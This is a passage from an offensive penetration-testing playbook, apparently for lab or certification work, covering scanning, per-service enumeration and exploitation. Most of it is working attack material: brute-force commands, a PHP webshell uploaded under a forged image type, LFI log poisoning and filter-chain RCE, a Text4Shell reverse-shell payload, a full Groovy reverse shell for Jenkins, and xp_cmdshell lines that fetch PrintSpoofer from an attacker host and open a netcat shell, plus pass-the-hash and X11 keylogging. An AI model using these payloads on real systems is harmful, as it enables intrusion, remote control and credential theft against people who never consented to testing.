- After each shell: **first enumeration, then exploit**. Never exploit blindly.

## 0.4 Methodology additions

- Quick multi-protocol check with `nxc` on SMB/RDP/WinRM/SSH
- Check out unusual services: `1978/unisql`, `8021/freeswitch`, `20000/usermin`, `3003/aerospike`, `8000/JDWP`, `9099`, `9999`
- Checking SNMP and `NET-SNMP-EXTEND-MIB` for command execution
- Checking `.git` exposure and `git-dumper`
- Checking zip backups and chaining zip files
- Check `ConsoleHost_history.txt`, PuTTY Sessions, LSASS dump, SAM/SYSTEM/SECURITY, `ntdsutil`
- Checking `LocalAccountTokenFilterPolicy` after being admin
- Check `netsh portproxy` and `ligolo-ng` for pivot

---


## 0.5 Operation life cycle (from zero to root)

```
SCOPE  →  RECON  →  ENUM  →  FOOTHOLD  →  SHELL  →  LOCAL ENUM  →  PRIVESC  →  ROOT/SYSTEM
                                   ↑                                              │
                                   └──────────  PIVOT / AD  ←──── LOOT ←────────── ┘
```

| Stage | Key question | Verifiable output | Default tool |
|---|---|---|---|
| Scope | What is allowed? | IP/domain/account list + test rules | Document scope, PTP |
| Recon | What attack surface is there? | Domains, technology, employees, leaks | subfinder, amass, theHarvester |
| Enum | What service on what port? | Banner, version, routes, users | nmap, whatweb, ffuf, enum4linux-ng |
| Foothold | Which weakness can be exploited? | Initial shell + proof of execution | sqlmap, msf, curl, hydra |
| Shell | How stable is it? | Full TTY + file transfer | rlwrap, socat, pwncat-cs |
| Local Enum | What is wrong with these hosts? | List of vectors with evidence | linPEAS, winPEAS, pspy, Seatbelt |
| PrivEsc | Which vector reaches the higher level? | uid=0 / NT AUTHORITY\SYSTEM | GTFOBins, Potato, CERTIFY |
| Loot/Pivot | What makes the network open? | creds, hash, tunnel | secretsdump, chisel, ligolo |

## 0.6 Operational rules that determine test quality

1. **Enumeration Before Exploit**: Every extra minute of Enum eliminates hours of Trial-and-Error.
2. **Record every finding immediately**: command + output + time + host. A finding that is not documented does not exist.
3. **Test Credential Reuse Systematically**: Test any user/password on FTP, SSH, SMB, WinRM, RDP, MSSQL, Web, WP, VNC and SNMP.
4. **Always take a backup of the state before the change** (config file, service, registry) so that there is a way back.
5. **Choose the quietest method**: Read File > Modify File > Run Code > Restart Service > Kernel Exploit.
6. **Change only one variable at a time** so that the cause of success/failure can be identified.
7. **If you get stuck on one vector for 20 minutes, move on to the next one** and then come back (Rabbit Hole Management).
8. **In the real environment, observe timing and rate**: Aggressive scanning can crash production service.

## 0.7 Preparing the test environment

```bash
# Project folder structure
mkdir -p ~/engagements/$TARGET/{recon,scans,loot,exploits,screenshots,report}
cd ~/engagements/$TARGET
export TARGET=10.10.10.10
export LHOST=10.10.14.5
export LPORT=443

# Record everything with a timestamp
exec > >(tee -a "recon/session_$(date +%F_%H%M).log") 2>&1

# Standard wordlists
ls /usr/share/seclists/Discovery/Web-Content/
# raft-small-words.txt / directory-list-2.3-medium.txt / common.txt
# Usernames/xato-net-10-million-usernames.txt
# Passwords/rockyou.txt (if not opened: gunzip)
```

### 0.7.1 note taking format (one file per host)

```markdown
## HOST: 10.10.10.10 (hostname)
### Ports
- 22/tcp OpenSSH 8.2p1
- 80/tcp Apache 2.4.49
### Creds
- user:pass (source: /var/www/.env)
### Findings
- [ ] CVE-2021-41773 path traversal → RCE (evidence: scans/apache_41773.txt)
### Next
- [ ] test SUID; [ ] check cron; [ ] pivot 10.10.10.0/24
```

## 0.8 Evidence Handling

```bash
# Save tools output with meaningful name
nmap -sCV -p- -oA scans/full_tcp_$TARGET $TARGET
ffuf -u http://$TARGET/FUZZ -w wl.txt -o scans/ffuf_$TARGET.json -of json

# Screenshot with timestamp (for UI findings)
import -window root screenshots/$(date +%s)_admin_panel.png

# Hash file evidence for authenticity
sha256sum scans/* > scans/SHA256SUMS

# Extract command from history for reporting
history | tail -100 > recon/commands.log
```

**Golden rule of evidence:** Every discovery must contain 4 components: (1) exact request/command, (2) exact response/output, (3) identity and access level, (4) time and host. Without these four components, the finding is "allegation" and not "witness".

## 0.9 OPSEC and noise control

```bash
# Reduce nmap noise
nmap -sS -T2 --max-rate 100 -p- $TARGET

# Delay between requests in ffuf
ffuf -u http://$TARGET/FUZZ -w wl.txt -rate 20 -p 0.1

# Progressive port scanning instead of -p- on all hosts
nmap -sS --top-ports 1000 -T3 -iL hosts.txt -oA scans/top1000
```

| Risk | Sign | Risk reduction |
|---|---|---|
| Service crash | Service interruption after scan/exploit | Test on copy version, Avoid `-T4+` on ICS/DB |
| Account locked | Lockout Policy | Before Spraying, Read the Policy (`net accounts`) |
| WAF Block | 403/429 sudden | Reduce Rate, change UA, use authorized proxy |
| to be identified | Alert in SIEM | Scheduling outside working hours, coordinating with the Blue Team |
| Contamination of evidence | Change file/log | Read before writing, backup before changing |

## 0.10 Common Traps (Anti-Patterns)

- **Early Brute Force** on SSH/RDP without Enum → account lockout and full log.
- **Execution of general Exploit without checking the version** → Service crash or not getting Shell.
- **Forget UDP** → SNMP, TFTP, IPMI, DNS, NTP and IKE are hidden behind TCP.
- **Ignoring Internal Services** → After the first Foothold, don't scan again from zero; Scan from the inside.
- **Not having a stable shell** → All paths are lost with an SSH crash; Prepare `tmux` + `socat`/`chisel` from the beginning.
- **Losing Credential** → Register each Credential in a single file with source.

## 0.11 Time estimation and prioritization

| Time budget | The most productive tasks |
|---|---|
| The first 15 minutes | `nmap -sCV top1000` + HTTP check + banners |
| 1 hour | Full Enum of Open Services + Dir Brute + Default Credential Check |
| 3 hours | Testing authentication techniques, uploading, injection, file access |
| After Foothold | Auto+Manual Local Enum, then PrivEsc and Pivot |

## 0.12 "When what to do" decision map

```
Is the host alive?
 ├─ No → ARP/ICMP/Firewall check, pivot host scan, IPv6 test
 └─ Yes → Open port?
      ├─ only 80/443 → Web Deep Dive (Chapter 5)
      ├─ SMB/445 → Enum + Relay + Creds (Chapters 4 and 11)
      ├─ SSH/22 → Targeted Key/Creds/Brute
      ├─ DB → Default Creds + RCE from DB (Chapter 6)
      └─ anonymous service → Banner Grab + CVE search
```


# 1. Discovery and Port Scanning


```
start
 ├── Do you have a single IP? → Go directly to the port scan (1.2)
 ├── Do you have a range/subnet? → First host discovery (1.1)
 └── inside the network (after pivot)? → arp/ip neighbor (1.5) + scan through proxy (1.6)
```


## 1.1 Discovering live hosts

```bash
# ARP ping (fastest on L2 LAN)
nmap -sn -PR 10.10.110.0/24

# ICMP + large subnet
nmap -sn 10.10.110.0/24 -oA hosts_alive

# Alternate fping
fping -a -g 10.10.110.0/24 2>/dev/null
```

| Component      | Explanation                                  |
| ---------- | -------------------------------------- |
| `-sn`      | Ping only, no port scanning               |
| `-PR`      | ARP ping (only works on local network) |
| **Expected** | List of live IPs                        |

## 1.2 Quick port scan (the first step on any host)

```bash
# Fast, show only open ports
nmap TARGET

# Faster: RustScan (if installed)
sudo rustscan -a TARGET -u 5000 -- -sCV -Pn -oA scan_nmap
```

**Expect:** Common open TCP ports.

## 1.3 Full scan with service detection

```bash
nmap -sV -sC -p 21,22,65000 10.10.110.100
```

| Component | Explanation |
|-------|-------|
| `-sV` | Version detection |
| `-sC` | Default NSE scripts |
| **Expected** | Exact version of services + NSE information |

## 1.4 Full scan of all ports (always run in background)

```bash
# All 65,535 high-speed TCP ports
sudo nmap -T4 -sC -sV -p- --min-rate=1000 TARGET -oA full_tcp

# Just a quick discovery of open ports, then a deep scan on them
nmap -p- --min-rate=1000 TARGET -oG - | grep -oP '\d+/open' # List of ports
nmap -sV -sC -p 21,22,80,443,... TARGET -oA deep
```

| Component             | Explanation                   |
| ----------------- | ----------------------- |
| `-p-`             | All 65535 ports          |
| `-sV`             | Version detection              |
| `-sC`             | Default NSE scripts |
| `--min-rate=1000` | At least 1000 packets per second |

## 1.5 UDP scanning (run in parallel with TCP — don't forget UDP)

```bash
sudo nmap -sU -Pn --top-ports 20 --open -T4 TARGET
nmap -sU -F -sV -T4 TARGET
# Dedicated SNMP
nmap -p161 -sU -A TARGET
```

> **IF** port `161/udp` was open → Go to **SNMP (3.15)**.
> **IF** port `69/udp` (TFTP) or `53/udp` (DNS) → corresponding enumeration.

## 1.6 Discovering internal hosts (after the first foothold)

```bash
arp -a
ip neigh
arp -a | awk '{print $2}' | tr -d '()' | sort -t. -k4 -n
cat /etc/hosts
```

**Expected:** Sorted list of internal IPs.

## 1.7 Scanning from the inside (web sweep on the internal network)

```bash
nmap -sT -Pn -p 80,443,8080,8000,8443 --open -oN /tmp/web_scan.txt 10.10.10.1,5,10,12,13,17,19,20,101,102
```

| Component | Explanation |
|-------|-------|
| `-sT` | TCP connect (necessary to work through proxychains proxy) |
| `-Pn` | No ping |

## 1.8 Port Scan from within Windows (without nmap)

```powershell
# Common ports
21,22,80,135,443,445,3389,5985,5986 | ForEach-Object {
  $test = Test-NetConnection TARGET -Port $_ -WarningAction SilentlyContinue
  if ($test.TcpTestSucceeded) { "[+] Port $_ is OPEN!" }
}

# Full scan
1..65535 | ForEach-Object {
  $client = New-Object System.Net.Sockets.TcpClient
  $connection = $client.BeginConnect("TARGET", $_, $null, $null)
  $wait = $connection.AsyncWaitHandle.WaitOne(100, $false)
  if ($wait -and $client.Connected) { "[+] Port $_ is OPEN!" }
  $client.Close()
}
```

## 1.9 Banner grab manually

```bash
nc -nv TARGET PORT
# Then type: help or version
```

---



# 2. Open Port Decision Table → Action

> This table is the heart of the enumeration. After scanning, go to the corresponding section in Chapter 3 for **any open port**.

| Port | Service | First action | Section |
|------|-------|-------------|-----|
| 21 | FTP | anonymous login + version → searchsploit | 3.1 |
| 22 | SSH | Version → user enum / brute (last option) / exposed key | 3.2 |
| 23 | Telnet | Default banner + creds | — |
| 25/465/587 | SMTP | user enum (VRFY/RCPT) | 3.3 |
| 53 | DNS | zone transfer | 3.4 |
| 79 | Finger | user enum | — |
| 80/443/8080/8000/8443 | HTTP(S) | whatweb → dir brute → vhost → CVE | 3.5 |
| 88 | Kerberos | → Domain is → Go AD (Chapter 8) | Chapter 8 |
| 110/995 | POP3 | creds → read emails | — |
| 111/2049 | NFS/RPC | showmount → mount | 3.6 |
| 135/139/445 | SMB/RPC | enum4linux / nxc / null session | 3.7 |
| 161 (udp) | SNMP | community string brute → walk | 3.15 |
| 389/636/3268 | LDAP | anonymous bind → dump | Chapter 8 |
| 1433 | MSSQL | login → xp_cmdshell | 3.8 |
| 1521 | Oracle | odat / SID brute | 3.16 |
| 1978 | UniSQL | exploit 49601 | 3.17 |
| 2049 | NFS | showmount -e | 3.6 |
| 3003 | Aerospike | CVE-2020-13151 | 3.17 |
| 3306 | MySQL | login → UDF / creds | 3.9 |
| 3389 | RDP | login / BlueKeep / nla | 3.10 |
| 5432 | PostgreSQL | login → COPY FROM PROGRAM | 3.9 |
| 5985/5986 | WinRM | evil-winrm with creds | 3.11 |
| 6379 | Redis | unauth → RCE/webshell/ssh key | 3.16 |
| 8000 | JDWP/HTTP | ps java → jdwp exploit | 3.17 |
| 8021 | FreeSWITCH | CVE mod_event_socket | 3.17 |
| 8083 | Vesta | vesta RCE | 3.17 |
| 20000 | Usermin | exploit 50234 | 3.17 |
| 9099/9999/any unknown port | ? | banner grab + searchsploit | 1.9 |

**Rule:** Any service/port whose version you know → `searchsploit <service> <version>` immediately.

---



# 3. Service-by-service enumeration

## 3.1 FTP (21)

```bash
# 1. Anonymous version and test
nmap -p21 -sV -sC TARGET
ftp TARGET        # user: anonymous pass: (empty or anonymous)
# inside ftp:
ls -la
binary
mget *            # Download all files
```

**FTP decision tree:**
```
Open FTP
 ├── anonymous did it work?
 │ ├── Yes → mget * → Sensitive files? (id_rsa, config, backup, .pdf)
 │ │ └── id_rsa found → chmod 600 → ssh -i (3.2)
 │ │ └── PDF/doc found → Exiftool to extract author/user
 │ └── No → continue
 ├── Do you have the ability to upload + webroot right here? → Upload webshell
 └── Vulnerable version? → searchsploit (eg vsftpd 2.3.4 backdoor, ProFTPd)
```

```bash
# Extracting usernames from PDFs (after downloading)
exiftool *.pdf | grep Author

# brute force (last option)
hydra -L users.txt -P users.txt ftp://TARGET -t 50
hydra -l user -P /usr/share/wordlists/rockyou.txt ftp://TARGET

# Real example: SSH key from FTP
ftp TARGET      # kiero/kiero
get id_rsa
chmod 600 id_rsa
ssh john@TARGET -i id_rsa
```

## 3.2 SSH (22)

```bash
nmap -p22 -sV TARGET      # Version
```

**SSH decision tree:**
```
Open SSH
 Do you have a ├── credential (from another place)? → ssh user@TARGET
 ├── Did you find id_rsa? → chmod 600 id_rsa; ssh -i id_rsa user@TARGET
 │ └── with passphrase? → ssh2john id_rsa > hash; john hash
 ├── Do you have a username but no password? → Targeted brute (careful, account lock!)
 └── Do you have anything? → Abandon SSH for now, exploit another service
```

```bash
# brute (targeted, with tool)
nxc ssh TARGET -u 'stuart' -p 'BreakingBad92'
hydra -l stuart -p BreakingBad92 ssh://TARGET
medusa -h TARGET -u stuart -p BreakingBad92 -M ssh

# MSF
use auxiliary/scanner/ssh/ssh_login
set RHOSTS TARGET; set USERNAME stuart; set PASSWORD BreakingBad92; run

# Private key crack
ssh2john id_rsa > id_rsa.hash
john id_rsa.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

## 3.3 SMTP (25/465/587)

```bash
nmap -p25 --script smtp-commands,smtp-enum-users TARGET
# Manual user enum
nc -nv TARGET 25
VRFY root
VRFY admin
# with tools
smtp-user-enum -M VRFY -U users.txt -t TARGET
smtp-user-enum -M RCPT -U users.txt -t TARGET
```

## 3.4 DNS (53)

```bash
# zone transfer (if you have a domain)
dig axfr @TARGET domain.local
host -l domain.local TARGET
dnsrecon -d domain.local -t axfr -n TARGET
# reverse
dig -x TARGET @TARGET
```

## 3.5 HTTP / HTTPS (80/443/8080/8000/8443) — the most important vector

### 3.5.1 Web Decision Tree (Full)

```
open web
 ├── [Step 1] Technology identification
 │ whatweb / wappalyzer / headers / error page
 │        ├── WordPress → wpscan (3.5.2)
 │        ├── Joomla/Drupal → joomscan/droopescan
 │        ├── Jenkins → / script console (3.5.8)
 │        ├── Tomcat → /manager with default creds → war deploy
 │        ├── Git exposed (.git) → git-dumper (3.5.6)
 │ └── specific framework with CVE → searchsploit (3.5.7)
 │
 ├── [Step 2] Content discovery (always)
 │     gobuster/feroxbuster/dirsearch + vhost fuzzing
 │ ├── login panel → brute / SQLi auth bypass / default creds
 │ ├── file upload → webshell (3.5.5)
 │ ├── parameter ?page=/?file=/?include= → LFI test (3.5.3)
 │ ├── ?id=/?cat= parameter → SQLi test (3.5.4)
 │ └── backup file (.bak .swp .old .zip) → source/creds
 │
 └── [Step 3] If you got the source → Look for vulnerable creds/keys/logic
```

### 3.5.2 Identify and discover the directory

```bash
whatweb http://TARGET
curl -sI http://TARGET                       # Headers
curl -s http://TARGET/ | head -50            # Main page

# brute directory
gobuster dir -u http://TARGET -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html,bak,zip -t 50
gobuster dir -u http://10.10.110.100:65000 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html
feroxbuster -u http://TARGET -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
dirsearch -u http://TARGET/ -e php,txt,html,bak,swp,old,zip
dirsearch -u http://10.10.110.100:65000/wordpress/ -e swp,bak

# vhost / subdomain fuzzing (if you see the domain)
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://TARGET -H "Host: FUZZ.domain.local" -fs <baseline_size>
gobuster vhost -u http://TARGET -w subdomains.txt --append-domain
```

| Component | Explanation |
|-------|-------|
| `-x` | Additional suffixes |
| `-e swp,bak` | Backup files |
| **Expected** | `/wordpress`, `/wp-login.php`, `wp-config.php.swp` |

> **Note:** `.swp` file = temporary Vim file = source copy. `.bak/.old` file = backup source.

**Extract from SWP:**

```bash
strings wp-config.php.swp | grep -i -E "DB_NAME|DB_USER|DB_PASSWORD"
```

**Expected:** `DB_USER=shaun`, `DB_PASSWORD=password`.

### 3.5.3 WordPress

```bash
wpscan --url http://TARGET/wordpress --enumerate u,p,t,vp    # users, plugins, themes, vuln plugins
wpscan --url http://TARGET/wordpress --enumerate
wpscan --url http://10.10.110.100:65000/wordpress --enumerate

# Creating a dedicated dictionary of site content
cewl -w words.txt -d 2 -m 4 --with-numbers http://TARGET/wordpress/
cewl -w words.txt -d 2 -m 4 --with-numbers http://$TARGET/wordpress/

# User brute
wpscan --url http://TARGET/wordpress --passwords words.txt --usernames user
hydra -l user -P words.txt 'http-post-form://TARGET/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=Error' -t 16
hydra -l user -P words.txt 'http-post-form://.../wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=Error' -t 16
```

**Expected:** WP version, users, plugins. Example: `$USER:$PASS`.

**WP Tree:**
```
WordPress
 ├── Did you get admin creds? → wp-admin → Appearance>Theme Editor → PHP at 404.php → RCE
 ├── Vulnerable plugin? → searchsploit <plugin>
 └── xmlrpc enabled? → faster brute
```

### 3.5.4 LFI → RCE (tree)

```
Suspicious parameter (?page=, ?file=, ?include=, ?lang=, ?path=)
 ├── [Test 1] Simple LFI
 │     curl "http://TARGET/nav.php?page=../../../../../../etc/passwd"
 │ └── Did you see /etc/passwd? → LFI confirmed
 ├── [Test 2] Reading source with php://filter
 │ → Get PHP source, look for creds/logic
 ├── [Test 3] Convert to RCE:
 │     ├── php://filter chain → RCE (3.5.3.c) → The best modern method
 │ ├── Log poisoning (/var/log/apache2/access.log with malicious User-Agent)
 │     ├── /proc/self/environ poisoning
 │     ├── PHP session (/var/lib/php/sessions/sess_<PHPSESSID>)
 │ └── data:// or expect:// wrapper (if enabled)
 └── RFI possible? (allow_url_include=On) → ?page=http://LHOST/shell.txt
```

```bash
# LFI test
curl -s "http://TARGET/nav.php?page=../../../../../../etc/passwd"
curl -s "http://10.10.10.10/nav.php?page=../../../../../../etc/passwd"

# Reading source with base64 filter
curl -s "http://TARGET/nav.php?page=php://filter/convert.base64-encode/resource=/var/www/html/nav.php"
curl -s "http://10.10.10.10/nav.php?page=php://filter/convert.base64-encode/resource=/var/www/html/nav.php"
echo 'PD9waHAK...' | base64 -d

# Log poisoning
curl "http://TARGET/" -A "<?php system(\$_GET['c']); ?>"
curl "http://TARGET/nav.php?page=/var/log/apache2/access.log&c=id"
```

**Expected:** Output `/etc/passwd` = LFI Confirmation. Raw PHP source for testing 2.

#### 3.5.4.1 3.5.3. C. RCE with PHP Filter Chain (the strongest LFI→RCE method)

```bash
git clone https://github.com/synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
# Put the large output string instead of the parameter value:
curl -s -X POST "http://TARGET/nav.php" --data-urlencode "page=<URL>" --data "c=id"
curl -s -X POST "http://10.10.10.10/nav.php" --data-urlencode "page=<URL>" --data "c=id"
# Expected: uid=33(www-data)
```

### 3.5.5 SQL Injection (tree)

```
Numeric/text parameter (?id=, ?cat=, ?user=)
 ├── [Test] Add ' → SQL error?
 │     curl "http://TARGET/category.php?id=2'"
 ├── You saw an error → sqlmap
 │     ├── --dbs → Database list
 │     ├── -D db --tables → Tables
 │     ├── -D db -T users --dump → extraction
 │     └── --os-shell → Direct RCE (if possible)
 ├── auth bypass? → ' OR 1=1-- in the login form
 You got hash └── → hashcat/john → Go back and login
```

```bash
# Quick test
curl -s "http://TARGET/blog/category.php?id=2'"
curl -s "http://10.10.10.12/blog/category.php?id=2'"

# sqlmap
sqlmap -u "http://TARGET/blog/category.php?id=2" --dbs --batch
sqlmap -u "http://TARGET/blog/category.php?id=2" -D flag --tables --batch
sqlmap -u "http://TARGET/blog/category.php?id=2" -D flag -T flag --dump --batch
sqlmap -u "..." -D flag -T flag --dump --batch

# RCE was possible if you were a DBA and stacked queries
sqlmap -u "..." --os-shell
sqlmap -u "..." --file-write local.php --file-dest /var/www/html/shell.php

# Extracted hash crack
john user.hash --format=Raw-MD5 --wordlist=/usr/share/wordlists/rockyou.txt
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt
```

**expect:** DB list + flag.

### 3.5.6 Upload webshell (tree)

```
Upload form found
 ├── direct php extension accepted? → Upload shell.php
 ├── extension filter? → Try: .phtml .php3 .php5 .phar .pht
 ├── content-type filter? → Forge type=image/jpeg (example below)
 Does ├── check magic bytes? → GIF89a; Before <?php
 └── Where is the upload path? → gobuster on /uploads /images /files
```

```bash
echo '<?php system($_GET["c"]); ?>' > /tmp/s.php

# Real example with fake content-type in registration form
curl -s -L "http://TARGET/app/registerH.php" \
  -F "u_name=wsh101" -F "f_name=Web" -F "pwd=wsh101" \
  -F "e_mail=wsh@x.com" -F "gender=1" -F "dob=1990-01-01" \
  -F "ima=@/tmp/s.php;type=image/jpeg" -F "sta=State" -F "cou=Country"

curl -s -L "http://10.10.10.13/app/registerH.php" \
  -F "u_name=wsh101" -F "f_name=Web" -F "pwd=wsh101" \
  -F "e_mail=wsh@x.com" -F "gender=1" -F "dob=1990-01-01" \
  -F "ima=@/tmp/s.php;type=image/jpeg" -F "sta=State" -F "cou=Country"

# execution
curl -s "http://TARGET/app/ups/s.php?c=whoami"
curl -s "http://10.10.10.13/app/ups/s.php?c=whoami"
```

**Expected:** `WS01\user`.

### 3.5.7 Git Exposure

```bash
# discover
gobuster dir -u http://TARGET/ -w /usr/share/wordlists/dirb/common.txt -k -t 50 -e
# If you see /.git/HEAD:
git-dumper http://TARGET/.git/ out_dir
cd out_dir
git log
git diff HEAD^ HEAD
git diff-tree -p HEAD
git log -S "pass" -p          # Password search in history
git show <COMMIT_HASH>

# Alternative method
wget -r "http://TARGET/.git/"
cd TARGET && git log && git show <COMMIT_HASH>
```

### 3.5.8 Common Web CVEs

#### 3.5.8.1 Apache Commons Text / Text4Shell (CVE-2022-42889)

```bash
curl http://TARGET:8080/CHANGELOG          # Confirmation of version 1.8
# Apache Commons Text 1.8

# Method 1
curl 'http://TARGET:8080/search?query=%24%7Bscript%3Ajavascript%3Ajava.lang.Runtime.getRuntime%28%29.exec%28%27busybox%20nc%20LHOST%204444%20-e%20sh%27%29%7D%25'

# Safer way with --data-urlencode:
curl -G --data-urlencode 'query=${script:javascript:java.lang.Runtime.getRuntime().exec("busybox nc LHOST 4444 -e sh")}%' http://TARGET:8080/search
```

### 3.5.9 Jenkins RCE

```
Did you see Jenkins?
 ├── login with default/leaked creds → Manage Jenkins > Script Console (/script)
 └── Do you have access to /script without auth? → Run Groovy directly
```

Login with `Admin_129834765:$PASS` → `/script`:

```groovy
// In /script — Groovy reverse shell
Thread.start {
  String host="LHOST"; int port=4445; String cmd="/bin/bash";
  Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
  Socket s=new Socket(host,port);
  InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
  OutputStream po=p.getOutputStream(),so=s.getOutputStream();
  while(!s.isClosed()){
    while(pi.available()>0)so.write(pi.read());
    while(pe.available()>0)so.write(pe.read());
    while(si.available()>0)po.write(si.read());
    so.flush();po.flush();Thread.sleep(50);
    try{p.exitValue();break;}catch(Exception e){}
  };p.destroy();s.close();
}
```

## 3.6 NFS / RPC (111 / 2049)

```bash
showmount -e TARGET                 # List of shares
mkdir /mnt/nfs
sudo mount -t nfs TARGET:/share /mnt/nfs -o nolock
# If it was no_root_squash → privesc:
# Create a SUID file on the target, or write to mount as root
```

> **IF** `no_root_squash` in export → make a SUID-root binary on share → run on target = root.

## 3.7 SMB / RPC (135 / 139 / 445)

```bash
# Version and general information
nmap -p445 --script "smb-os-discovery,smb-enum-shares,smb-enum-users,smb-security-mode,smb-vuln*" TARGET

# Fast multi-protocol
nxc smb TARGET
nxc smb TARGET -u '' -p ''                 # null session
nxc smb TARGET -u 'guest' -p ''

# full enum
enum4linux -a TARGET
enum4linux-ng -A TARGET
enum4linux 10.10.10.20

# List and connect share
smbclient -L //TARGET/ -N
smbclient //TARGET/share -N
smbclient -L //10.10.10.20
smbclient //10.10.10.17/share
smbmap -H TARGET -u null
smbmap -H TARGET -u user -p pass

# CME multi-host
crackmapexec smb 10.10.10.0/24
crackmapexec smb 10.10.10.20 --users
```

**SMB Tree:**
```
445 open
 ├── null/guest session? → smbclient/smbmap → Sensitive file?
 ├── SMBv1 enabled + unpatched? → MS17-010 (Windows 7)
 Do you have ├── creds? → nxc smb -u -p → 
 │     ├── (Pwn3d!) = admin → psexec/wmiexec/smbexec → shell
 │     ├── -M lsassy → dump the hash
 │     └── --shares → File access
 └── writable share + webroot? → webshell
```

```bash
# Run the command with admin creds
impacket-psexec TARGET -u administrator -p 'PASS'
impacket-wmiexec domain/user:pass@TARGET
impacket-smbexec TARGET -u administrator -p 'PASS'
nxc smb TARGET -u administrator -p 'PASS' --local-auth -x whoami
```

## 3.8 MSSQL (1433)

```bash
impacket-mssqlclient $USER:$PASS@TARGET
impacket-mssqlclient $USER:$PASS@10.10.10.5
impacket-mssqlclient domain/sql_svc:$PASS@TARGET -windows-auth
mssqlclient.py $USER:$PASS@10.10.10.5
```

```sql
-- Enable xp_cmdshell
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami /priv';
-- Download and run the tool
EXEC xp_cmdshell 'powershell -c "curl.exe http://LHOST:9999/PrintSpoofer64.exe -o C:\Users\Public\ps.exe"';
EXEC xp_cmdshell 'C:\Users\Public\ps.exe -c "nc64.exe LHOST 9999 -e powershell"';
EXEC xp_cmdshell 'powershell -c "curl.exe http://LHOST:9999/PrintSpoofer64.exe -o C:\Users\Public\PrintSpoofer64.exe"';
EXEC xp_cmdshell 'C:\Users\Public\PrintSpoofer64.exe -c "nc64.exe LHOST 9999 -e powershell"';
```

> **IF** Output `whoami /priv` contained `SeImpersonatePrivilege` → Go to **Potato (Chapter 7)**.

**Expected:** `SeImpersonatePrivilege: Enabled` → Potato.

## 3.9 MySQL (3306) / PostgreSQL (5432)

```bash
# MySQL
mysql -h TARGET -u root -p
# Inside: SELECT version(); SELECT load_file('/etc/passwd'); -- if FILE priv
# Write a webshell
# SELECT '<?php system($_GET[c]);?>' INTO OUTFILE '/var/www/html/s.php';

# PostgreSQL
psql -h TARGET -U postgres
# RCE in new versions:
# COPY cmd_exec FROM PROGRAM 'id';
```

## 3.10 RDP (3389)

```bash
# login
xfreerdp3 /u:'zachary' /p:'Th3R@tC@tch3r' /v:TARGET /cert:ignore +clipboard
rdesktop -u user -p pass TARGET
# brute (careful)
hydra -l admin -P rockyou.txt rdp://TARGET
nxc rdp TARGET -u users.txt -p passwords.txt
```

## 3.11 WinRM (5985 / 5986)

```bash
evil-winrm -i TARGET -u 'user' -p 'pass'
evil-winrm -i TARGET -u 'tom_admin' -H '4979d69d4ca66955c075c41cf45f24dc'   # pass-the-hash
evil-winrm -i TARGET -P 8888 -u user -p '$PASS'           # Proxy port
evil-winrm -i TARGET -u USER -p 'PASS'
evil-winrm -i TARGET -u USER -H 'NTLM_HASH'
evil-winrm -i TARGET -P 8888 -u USER -p 'PASS'
evil-winrm -i TARGET -u 'tom_admin' -H '4979d69d4ca66955c075c41cf45f24dc' -P 9999
nxc winrm TARGET -u users.txt -p passwords.txt --continue-on-success
```


## 3.12 Mail Servers (IMAP/POP3/Submission)

```bash
# Banner and features
nc -nv $IP 143
openssl s_client -connect $IP:993 -quiet
nc -nv $IP 110

# With Credential — read mailbox
curl -k --user 'user:pass' imaps://$IP/INBOX --request 'SEARCH ALL'
curl -k --user 'user:pass' "imaps://$IP/INBOX;UID=1"
curl --user 'user:pass' pop3://$IP/1

# Count users with SMTP/IMAP
nmap -p143 --script imap-capabilities,imap-brute $IP
hydra -L users.txt -P rockyou.txt imap://$IP
hydra -L users.txt -P rockyou.txt pop3://$IP

# Emails containing Credential
grep -riE 'password|passwd|vpn|credential' /var/mail/* 2>/dev/null
```

**NOTE:** Accessing IMAP is often a way to find a VPN invite link, temporary password, or password reset token. After reading the inbox, check the Sent and Trash folders as well.

## 3.13 r-services (512-514), X11 (6000) and NFSv4

```bash
# r-services — trust-based authentication (hosts.equiv / .rhosts)
rlogin -l root $IP
rsh $IP id
rexec $IP id
# Test with current username
for u in root admin user; do rsh -l $u $IP id 2>/dev/null && echo "OK: $u"; done

# X11 — No authentication
xdpyinfo -display $IP:0
xwd -root -display $IP:0 -out screen.xwd && convert screen.xwd screen.png
x11vnc -display $IP:0 -auth /dev/null   # If available
# Keylog with xinput (requires access)
DISPLAY=$IP:0 xinput test-xi2 --root

# NFSv4 — no rpcbind
showmount -e $IP
mount -t nfs -o vers=4 $IP:/export /mnt/nfs
mount -t nfs -o vers=3,nolock $IP:/export /mnt/nfs
```

## 3.14 VPN and Remote Access Appliances

| Product | Route/sign | CVE indicator |
|---|---|---|
| Citrix ADC/NetScaler | `/vpn/../vpns/cfg/smb.conf` | CVE-2019-19781 (Path Traversal → RCE) |
| Fortinet FortiGate | `/remote/fgt_lang?lang=/../../../..` | CVE-2018-13379 (Credential Leak) |
| Pulse Secure | `/dana-na/auth/url_default/welcome.cgi` | CVE-2019-11510 (Arbitrary File Read) |
| Palo Alto GlobalProtect | `/global-protect/login.esp` | CVE-2024-3400 (Command Injection) |
| SonicWall SMA | `/cgi-bin/welcome` | CVE-2021-20038 |
| VMware vCenter | `/ui/`, `/sdk` | CVE-2021-21972 (Upload → RCE) |
| F5 BIG-IP | `/mgmt/tm/util/bash` | CVE-2022-1388 (Auth Bypass) |
| Cisco ASA | `/+CSCOE+/logon.html` | CVE-2020-3187 |
| Zyxel | `/cgi-bin/` | CVE-2023-28771 |

```bash
# Quick identification
curl -sk https://$IP/ -o /dev/null -w '%{http_code}\n'
whatweb -a 3 https://$IP
